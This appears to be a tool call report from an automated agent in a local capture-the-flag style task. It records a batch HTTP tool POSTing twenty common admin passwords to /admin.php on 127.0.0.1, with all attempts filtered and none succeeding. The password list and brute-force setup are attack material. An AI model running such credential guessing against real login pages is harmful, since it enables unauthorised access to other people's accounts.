# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2
- **Call ID**: 3ETlr88aLUKhpusKnkT02QsfBSV

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32843
body: |-
    username=admin&password=admin
    username=admin&password=password
    username=admin&password=123456
    username=admin&password=admin123
    username=admin&password=root
    username=admin&password=toor
    username=admin&password=pass
    username=admin&password=test
    username=admin&password=guest
    username=admin&password=master
    username=admin&password=qwerty
    username=admin&password=abc123
    username=admin&password=letmein
    username=admin&password=welcome
    username=admin&password=monkey
    username=admin&password=dragon
    username=admin&password=login
    username=admin&password=princess
    username=admin&password=football
    username=admin&password=shadow
concurrent: 5
content-type: application/x-www-form-urlencoded
delay-seconds: 0
exclude-size: "702"
https: auto
max-body-size: 4096
method: POST
paths: |-
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
    /admin.php
redirect-times: 0
regexp-match: (Welcome|Dashboard|flag|admin panel|success|logout|Welcome admin)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 20
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] === Batch Request Summary ===
[info] Total: 20, Success: 0, Filtered: 20, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3358301826.txt
[info] === Batch HTTP Request Results ===
Total Requests: 20
Successful: 0
Filtered: 20
Errors: 0


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
